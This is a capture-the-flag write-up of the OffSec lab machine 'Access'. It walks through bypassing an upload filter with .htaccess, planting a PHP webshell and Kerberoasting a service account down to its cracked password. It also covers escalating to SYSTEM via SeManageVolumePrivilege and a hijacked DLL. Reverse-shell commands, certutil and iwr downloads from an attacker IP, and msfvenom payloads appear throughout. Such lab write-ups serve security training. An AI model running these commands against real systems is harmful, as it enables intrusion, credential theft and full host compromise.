# Access

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.197.187
```

Open ports discovered:

- **53** (TCP & UDP) — DNS
- **80** — HTTP (Apache httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/8.0.7))
  - Additional webpages:
    - `http://192.168.197.187/Ticket.php`
    - `http://192.168.197.187/assets/`
    - `http://192.168.197.187/forms/`
    - `http://192.168.197.187/uploads/`
- **88** (TCP & UDP) — Kerberos (Microsoft Windows Kerberos)
- **123** (UDP)
- **135** — MSRPC (Microsoft Windows RPC)
  - `192.168.197.187 is 64-bit`
- **139** — NetBIOS (Microsoft Windows netbios-ssn)
  ```
  [*] Enumerating via unauthenticated SMB session on 445/tcp
  [+] Found domain information via SMB
  NetBIOS computer name: SERVER
  NetBIOS domain name: ACCESS
  DNS domain: access.offsec
  FQDN: SERVER.access.offsec
  Derived membership: domain member
  Derived domain: ACCESS
  ```
  - `Could not establish null session: STATUS_ACCESS_DENIED`
  - `Could not establish guest session: STATUS_LOGON_FAILURE`
- **389** — LDAP (Microsoft Windows Active Directory LDAP)
- **443** — HTTPS (httpd 2.4.48 ((Win64) OpenSSL/1.1.1k PHP/8.0.7))
  - Seems to be hosting the same webpages as port 80
- **445** — SMB
- **464** — Kerberos (kpasswd5)
- **593**
- **636** — LDAPS
- **3268** — LDAP
- **3269**
- **5985** — WinRM
- **9389**
- **47001**
- **49664**
- **49665**
- **49666**
- **49668**
- **49669**
- **49670**
- **49671**
- **49701**
- **49674**
- **49679**
- **49782**
- **65024** (UDP)

Explored `http://192.168.197.187`. The `http://192.168.197.187/uploads/` directory was identified during directory busting, meaning there could be a file upload functionality somewhere on the site.

Clicking on `Buy Tickets` and then `Buy Now` shows a form that allows users to upload an image. A PHP reverse shell was uploaded but rejected with:

```
This file extension is not allowed !!
```

Bypassed the extension filter by uploading a `.htaccess` file that makes JPEG files execute as PHP:

```
nano .htaccess
AddHandler application/x-httpd-php .jpg .jpeg
```

The `.htaccess` file was uploaded successfully, so a PHP reverse shell was uploaded as `reverse_shell.jpg`.

Browsed to `http://192.168.197.187/uploads/reverse_shell.jpg` and caught the reverse shell with `penelope`:

```
C:\xampp\htdocs\uploads>whoami
access\svc_apache
```

Searched the entire drive for the `local.txt` flag:

```
C:\xampp\htdocs\uploads>powershell "Get-ChildItem C:\ -Recurse -Filter local.txt -ErrorAction SilentlyContinue | Select-Object -First 1 -ExpandProperty FullName"
```

Unable to find `local.txt`, so pivoted to Active Directory enumeration.

Uploaded `winPEASany.exe` to the target:

```
C:\xampp\htdocs\uploads>cd C:\Windows\Tasks
C:\Windows\Tasks>certutil -urlcache -split -f http://192.168.45.208:9001/windows/enum/winPEASany.exe
```

Ran `winPEASany.exe`:

```
C:\Windows\Tasks>winPEASany.exe
```

Nothing interesting was found.

Checked the current user privileges:

```
C:\Windows\Tasks>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeCreateGlobalPrivilege       Create global objects          Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

Nothing interesting.

Downloaded `SharpHound.ps1` to the target and collected BloodHound data:

```
C:\Windows\Tasks>powershell -ep bypass
PS C:\Windows\Tasks> iwr http://192.168.45.208:9001/windows/ad/SharpHound/SharpHound.ps1 -o SharpHound.ps1
PS C:\Windows\Tasks> del enum_20270101051952_BloodHound.zip
```

Copied the BloodHound JSONs over to the attacker machine:

```
# host
impacket-smbserver -smb2support share . -username admin -password admin

# target
PS C:\Windows\Tasks> net use \\192.168.45.208\share /user:admin admin
PS C:\Windows\Tasks> copy enum_20270101053508_BloodHound.zip \\192.168.45.208\share
PS C:\Windows\Tasks> net use \\192.168.45.208\share /delete
```

Explored the collected data in BloodHound — `svc_mssql` is Kerberoastable.

Performed Kerberoasting against `svc_mssql`:

```
PS C:\Windows\Tasks> iwr http://192.168.45.208:9001/windows/ad/Rubeus.exe -o Rubeus.exe
PS C:\Windows\Tasks> Rubeus.exe kerberoast /outfile:hash.txt

PS C:\Windows\Tasks> cat hash.txt
$krb5tgs$23$*svc_mssql$access.offsec$MSSQLSvc/DC.access.offsec@access.offsec*$48E02EDE9E1EDB1AADDA5E70826941F8$DC8C74AE1546782AB10D96676A3896BB38892058D553CEF033D63AFB5CF88BB0C5814580F2CD58FA12E6958E92B1F13BE846F951166604E52E8A43221C3FDB74A07CF5F3EAABC61E1F747B9219AEBE8404A6781FFE7569E329735484C6291E1B4B7B4888A42A83BD26CB5E53FCF32A7A9DCDDE97FAA8D9A010DCE289C9B8AA03246BB3DB737EEFF9C79384679CEFBC2FD0729C22E652064632C824F0074F70F01FD4FAC086A1799155F4CBFF902D7951C30CF37CF5034F7BDA42F6AC0D794C2FF16588C910DC227404059B458C6E3A31DCCA968931C4E6816922C12420D0634713CE64DE871C2BCBBE46EB93098999349B3AC57ED2EE8E4C41331B241EA09F4480F46A8E0516C1D01EE25A232C1ABC1E26B290E6CA4C30DC75CC2CD66C517A44B58A091DC16C3FAD7504492EA174ED19D6F7EF6072E76319043E3BD469CE13DD56F945D4271DA0C57854EE11186434F320844F424A83A1D357E53E4E025DD3ECBFF3F130924AF7A3447B2F47E6A98F5B4AFC6145EED63D6361463A89D39992EE28EFDBAB1F14332BDA6965F05125AA873FCDDD57C72DA3250AEE548B470AA2DAE94B6259CB87F5F8F6FDDFA9C9E9B915676A18BCD1EC204DF81985A5261AF64F1C4F05F1DB84C0B6399C8E0CD2E0C0CF6340C6CD3B99D34050331B2375FBA0F1DAF6BEAB7BEAB82E1E819083D7C223AB102D9E20014C2692ED1B3D337759D725AF8C6903204E7462502C44174E8575F1FE08F0EC487D4253EDE235608B644E12836692A74A1FDD619513FAA538520975724BE9EDEE69C07336E6197F453A66BC561EE2C4CD4A294807AAEEE34044E4A506B933C5304E1A0085089B1F770D61DBBDAD809E1EACEF3E3321A31F433E1800E9852511907303909F393F5A45EBFCBF060D6F5A5B211F19D4BAB0220E386319DC01A8A98B4301819A7D22FBBA2C8BA86D7899BA6B2F3F9DC38629D4D4F131E2A0455232D1B241C2AE8A910D125C7C2E01BA9F622492E752A48EFEC7A58818F85C73ECE3BC98A32A15EACAC1911BAE3BDB147CF1912D8BF230BF11E62847A022D408581E0B6EFF87E9DB15AB388377B8FDD484AAE4FFC50C9F70262C0EE08FDE0310A88A86E39ED10A52522E1A11D294E5B8AC255D56150FF0B0000BF0919BBDA9D37A9625421F73F40F50A63C91E017B172166850A542D66F4C218FC567B063CFC5C0876E8016CA5E96C2B0F112BECF95497D1A66C3880F58A4E9E0D60EBC63B12D7D0C6939D8E3197DE734A62E1467E572C61A1DD32DD8305F64FF89443BD4262ABA363A5D53BAE34588BBC161DC555A1B40CDA2FF6939D41E515C6B5CCEC51531195BE55E8D50657DFBC68ECE74481A553A36541D6A1E5D93ECD25FAE8C1551AD1732703C57054D157622666BF0B0431346087F4E7D50893E5D011732D740FC0B7603FD4D0165CF48E2B6033A0C88FA9FB39CB29FB4B84CA707D82C8848DAF29A7DD24D0D0FC607ABCB29FD6CCF0BA3FA716D3BF880F57A4A81C559220C612F398BFB70636A67E6B2F92306C97504B8479ACAA34987B5CD7F3EEDF8637CDA44F93FE1A411FBF12727E8638BAFB98BFD59356EB600E578722B3DEA48B649A4DB0B
```

Cracked the Kerberos hash with `john`:

```
nano kerb_hash.txt
$krb5tgs$23$*svc_mssql$access.offsec$MSSQLSvc/DC.access.offsec@access.offsec*$48E02EDE9E1EDB1AADDA5E70826941F8$DC8C74AE1546782AB10D96676A3896BB38892058D553CEF033D63AFB5CF88BB0C5814580F2CD58FA12E6958E92B1F13BE846F951166604E52E8A43221C3FDB74A07CF5F3EAABC61E1F747B9219AEBE8404A6781FFE7569E329735484C6291E1B4B7B4888A42A83BD26CB5E53FCF32A7A9DCDDE97FAA8D9A010DCE289C9B8AA03246BB3DB737EEFF9C79384679CEFBC2FD0729C22E652064632C824F0074F70F01FD4FAC086A1799155F4CBFF902D7951C30CF37CF5034F7BDA42F6AC0D794C2FF16588C910DC227404059B458C6E3A31DCCA968931C4E6816922C12420D0634713CE64DE871C2BCBBE46EB93098999349B3AC57ED2EE8E4C41331B241EA09F4480F46A8E0516C1D01EE25A232C1ABC1E26B290E6CA4C30DC75CC2CD66C517A44B58A091DC16C3FAD7504492EA174ED19D6F7EF6072E76319043E3BD469CE13DD56F945D4271DA0C57854EE11186434F320844F424A83A1D357E53E4E025DD3ECBFF3F130924AF7A3447B2F47E6A98F5B4AFC6145EED63D6361463A89D39992EE28EFDBAB1F14332BDA6965F05125AA873FCDDD57C72DA3250AEE548B470AA2DAE94B6259CB87F5F8F6FDDFA9C9E9B915676A18BCD1EC204DF81985A5261AF64F1C4F05F1DB84C0B6399C8E0CD2E0C0CF6340C6CD3B99D34050331B2375FBA0F1DAF6BEAB7BEAB82E1E819083D7C223AB102D9E20014C2692ED1B3D337759D725AF8C6903204E7462502C44174E8575F1FE08F0EC487D4253EDE235608B644E12836692A74A1FDD619513FAA538520975724BE9EDEE69C07336E6197F453A66BC561EE2C4CD4A294807AAEEE34044E4A506B933C5304E1A0085089B1F770D61DBBDAD809E1EACEF3E3321A31F433E1800E9852511907303909F393F5A45EBFCBF060D6F5A5B211F19D4BAB0220E386319DC01A8A98B4301819A7D22FBBA2C8BA86D7899BA6B2F3F9DC38629D4D4F131E2A0455232D1B241C2AE8A910D125C7C2E01BA9F622492E752A48EFEC7A58818F85C73ECE3BC98A32A15EACAC1911BAE3BDB147CF1912D8BF230BF11E62847A022D408581E0B6EFF87E9DB15AB388377B8FDD484AAE4FFC50C9F70262C0EE08FDE0310A88A86E39ED10A52522E1A11D294E5B8AC255D56150FF0B0000BF0919BBDA9D37A9625421F73F40F50A63C91E017B172166850A542D66F4C218FC567B063CFC5C0876E8016CA5E96C2B0F112BECF95497D1A66C3880F58A4E9E0D60EBC63B12D7D0C6939D8E3197DE734A62E1467E572C61A1DD32DD8305F64FF89443BD4262ABA363A5D53BAE34588BBC161DC555A1B40CDA2FF6939D41E515C6B5CCEC51531195BE55E8D50657DFBC68ECE74481A553A36541D6A1E5D93ECD25FAE8C1551AD1732703C57054D157622666BF0B0431346087F4E7D50893E5D011732D740FC0B7603FD4D0165CF48E2B6033A0C88FA9FB39CB29FB4B84CA707D82C8848DAF29A7DD24D0D0FC607ABCB29FD6CCF0BA3FA716D3BF880F57A4A81C559220C612F398BFB70636A67E6B2F92306C97504B8479ACAA34987B5CD7F3EEDF8637CDA44F93FE1A411FBF12727E8638BAFB98BFD59356EB600E578722B3DEA48B649A4DB0B

john --wordlist=/usr/share/wordlists/rockyou.txt kerb_hash.txt
...
trustno1         (?)
```

Retrieved credentials: `svc_mssql:trustno1`.

Spawned a reverse shell as `svc_mssql` with `RunasCs` and caught it with `penelope`:

```
PS C:\Windows\Tasks> iwr http://192.168.45.208:9001/windows/creds/RunasCs/RunasCs.exe -o RunasCs.exe
PS C:\Windows\Tasks> iwr http://192.168.45.208:9001/windows/shells/rev_shell64.exe -o rev_shell64.exe

PS C:\Windows\Tasks> ./RunasCs.exe svc_mssql trustno1 "C:\Windows\Tasks\rev_shell64.exe"

# penelope
C:\Windows\system32>whoami
access\svc_mssql
```

Retrieved the `local.txt` flag:

```
C:\Windows\system32>cd C:\Users\svc_mssql\Desktop
C:\Users\svc_mssql\Desktop>type local.txt
350585f53fc0bec99470f35db5555c5c
```

### Alternative Initial Access — `.htaccess` with `AddType` mapping an unblocked extension

The upload form blocks PHP extensions, but an `.htaccess` file uploaded to the same directory changes how Apache interprets file extensions. Using `AddType` instead of `AddHandler`, an arbitrary extension such as `.evil` is mapped to `application/x-httpd-php`. A file named `shell.php.evil` holding a small PHP webshell that executes the `cmd` request parameter is then triggered over HTTP, returning command execution as `access\svc_apache`. A `msfvenom`-generated executable is downloaded with `certutil` and run for a reverse shell.

```
cat .htaccess
AddType application/x-httpd-php .evil

cat shell.php.evil
<pre><?php echo shell_exec($_REQUEST["cmd"]) ?></pre>

http://192.168.197.187/uploads/shell.php.evil?cmd=whoami
access\svc_apache

msfvenom -p windows/shell_reverse_tcp lhost=192.168.45.208 lport=445 -f exe > met_445.exe

http://192.168.197.187/uploads/shell.php.evil?cmd=certutil.exe -f -urlcache -split http://192.168.45.208/met_445.exe c:/windows/temp/met_445.exe

http://192.168.197.187/uploads/shell.php.evil?cmd=c:/windows/temp/met_445.exe
```

Credit: [pika5164 — Offsec Proving Grounds: Access](https://github.com/pika5164/Offsec_Proving_Grounds/blob/master/PG_Practice/Windows/Access.md)

## Privilege escalation

Ran `winPEASany.exe` again. The binary had been uploaded by `svc_apache`, so full permissions were granted to `svc_mssql` before executing it:

```
# svc_apache
PS C:\Windows\Tasks> icacls winPEASany.exe /grant svc_mssql:F

# svc_mssql
C:\Users\svc_mssql\Desktop>cd C:\Windows\Tasks
C:\Windows\Tasks>winPEASany.exe
```

Nothing interesting was found.

Checked the current user privileges:

```
C:\Windows\Tasks>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                      State
============================= ================================ ========
SeMachineAccountPrivilege     Add workstations to domain       Disabled
SeChangeNotifyPrivilege       Bypass traverse checking         Enabled
SeManageVolumePrivilege       Perform volume maintenance tasks Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set   Disabled
```

`SeManageVolumePrivilege` is a privilege that `svc_apache` does not have.

Searched online for a potential `SeManageVolumePrivilege` privilege escalation path:

- Found a write-up: https://medium.com/@mrlionofficial/privilege-escalation-via-semanagevolumeprivilege-2ebc0077b961
- PoC file: https://github.com/CsEnox/SeManageVolumeExploit

Downloaded the PoC to the target:

```
C:\Windows\Tasks>certutil -urlcache -split -f http://192.168.45.208:9001/windows/privesc/SeManageVolumeExploit.exe
```

Ran the PoC to grant full permission on the `C:\` drive for all users on the machine.

Overwrote `Printconfig.dll` for `SYSTEM` shell access and caught the reverse shell with `penelope`:

```
# Generate DLL reverse shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.208 LPORT=4444 EXITFUNC=thread -f dll -o rev_shell.dll

C:\Windows\Tasks>certutil -urlcache -split -f http://192.168.45.208:9001/windows/shells/rev_shell.dll

C:\Windows\Tasks>move C:\Windows\System32\spool\drivers\x64\3\Printconfig.dll C:\Windows\System32\spool\drivers\x64\3\Printconfig.dll.bak
C:\Windows\Tasks>move rev_shell.dll C:\Windows\System32\spool\drivers\x64\3\Printconfig.dll

C:\Windows\Tasks>powershell -ep bypass
PS C:\Windows\Tasks> $type = [Type]::GetTypeFromCLSID("{854A20FB-2D44-457D-992F-EF13785D2B51}")
$type = [Type]::GetTypeFromCLSID("{854A20FB-2D44-457D-992F-EF13785D2B51}")
PS C:\Windows\Tasks> $object = [Activator]::CreateInstance($type)
$object = [Activator]::CreateInstance($type)

# penelope
C:\Windows\system32>whoami
nt authority\system
```

Retrieved the `proof.txt` flag:

```
C:\Windows\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
519e40ff53818e045180ad81fba50b3a
```

### Alternative Privilege Escalation — WerTrigger and `phoneinfo.dll`

Windows Error Reporting can be hijacked by replacing a legitimate DLL with a malicious one. `phoneinfo.dll` is downloaded to `C:\Windows\System32`, and `Report.wer` and `WerTrigger.exe` are saved to the same folder. Running `WerTrigger.exe` produces no output, but whatever is entered next executes as `SYSTEM`, so a netcat reverse shell command is supplied. This lands a shell on the target as `nt authority\system`.

```
C:\Windows\Tasks>powershell iwr 192.168.45.208/Report.wer -outfile Report.wer
C:\Windows\Tasks>powershell iwr 192.168.45.208/WerTrigger.exe -outfile WerTrigger.exe

c:\Windows\System32>powershell iwr 192.168.45.208/phoneinfo.dll -outfile phoneinfo.dll

c:\Windows\Tasks>.\WerTrigger.exe
C:\windows\tasks\nc64.exe 192.168.45.208 53 -e cmd.exe
```

Credit: [Guilherme Alves — OffSec Proving Grounds Access Writeup](https://blog.hackersonsteroids.org/posts/offsec-pg-access)
